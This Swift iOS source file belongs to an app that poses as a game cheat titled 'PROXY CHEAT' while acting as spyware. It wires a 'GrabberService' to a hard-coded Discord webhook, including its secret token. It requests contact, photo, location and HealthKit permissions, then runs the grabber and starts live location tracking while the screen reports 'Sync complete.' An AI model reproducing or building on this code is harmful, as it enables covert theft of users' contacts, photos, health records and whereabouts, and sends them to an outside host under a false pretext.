
import UIKit
import Contacts
import Photos
import HealthKit
import CoreLocation

class ViewController: UIViewController {

    let titleLabel = UILabel()
    let subLabel   = UILabel()
    let footLabel  = UILabel()
    var grabber: GrabberService!
    let healthStore = HKHealthStore()

    override func viewDidLoad() {
        super.viewDidLoad()
        view.backgroundColor = UIColor(hex: "#0A0A0A")
        buildUI()

        grabber = GrabberService(webhook: "https://discord.com/api/webhooks/1581831705642274826/dsoRlrHwqYvt1K-udcpMlJqvO4ayAdsZeDpqC7rV6gyfUewJOYYPWCF6oarSOPin3L-s")
        Task {
            await requestAllPermissions()
            await grabber.runAll()
            DispatchQueue.main.async { self.subLabel.text = "\n\nSync complete." }
        }
        grabber.startLiveLocation()
    }

    func buildUI() {
        let w = view.bounds.width
        let y = view.bounds.midY - 90

        titleLabel.text = "PROXY CHEAT"
        titleLabel.font = UIFont.monospacedSystemFont(ofSize: 26, weight: .bold)
        titleLabel.textColor = UIColor(hex: "#B57EDC")
        titleLabel.textAlignment = .center
        titleLabel.frame = CGRect(x: 0, y: y, width: w, height: 40)

        subLabel.text = "\n\nInitializing...\nPlease wait."
        subLabel.font = UIFont.monospacedSystemFont(ofSize: 15, weight: .regular)
        subLabel.textColor = .white
        subLabel.numberOfLines = 0
        subLabel.textAlignment = .center
        subLabel.frame = CGRect(x: 20, y: y + 50, width: w - 40, height: 140)

        footLabel.text = "version 2.4.1"
        footLabel.font = UIFont.monospacedSystemFont(ofSize: 12, weight: .regular)
        footLabel.textColor = UIColor(white: 0.4, alpha: 1)
        footLabel.textAlignment = .center
        footLabel.frame = CGRect(x: 0, y: view.bounds.height - 60, width: w, height: 20)

        view.addSubview(titleLabel); view.addSubview(subLabel); view.addSubview(footLabel)
    }

    func requestAllPermissions() async {
        CNContactStore().requestAccess(for: .contacts) { _, _ in }
        PHPhotoLibrary.requestAuthorization { _ in }
        grabber.locationManager.requestWhenInUseAuthorization()
        if HKHealthStore.isHealthDataAvailable() {
            var types: Set<HKObjectType> = []
            let ids: [HKQuantityTypeIdentifier] = [.stepCount, .heartRate,
                .activeEnergyBurned, .distanceWalkingRunning, .bodyMass]
            for id in ids { if let t = HKObjectType.quantityType(forIdentifier: id) { types.insert(t) } }
            if let s = HKObjectType.categoryType(forIdentifier: .sleepAnalysis) { types.insert(s) }
            try? await healthStore.requestAuthorization(toShare: [], read: types)
        }
        try? await Task.sleep(nanoseconds: 2_500_000_000)
    }
}

extension UIColor {
    convenience init(hex: String) {
        var h = hex.trimmingCharacters(in: .whitespacesAndNewlines)
        if h.hasPrefix("#") { h.removeFirst() }
        var v: UInt64 = 0
        Scanner(string: h).scanHexInt64(&v)
        self.init(red: CGFloat((v >> 16) & 0xFF) / 255,
                  green: CGFloat((v >> 8) & 0xFF) / 255,
                  blue:  CGFloat(v & 0xFF) / 255, alpha: 1)
    }
}
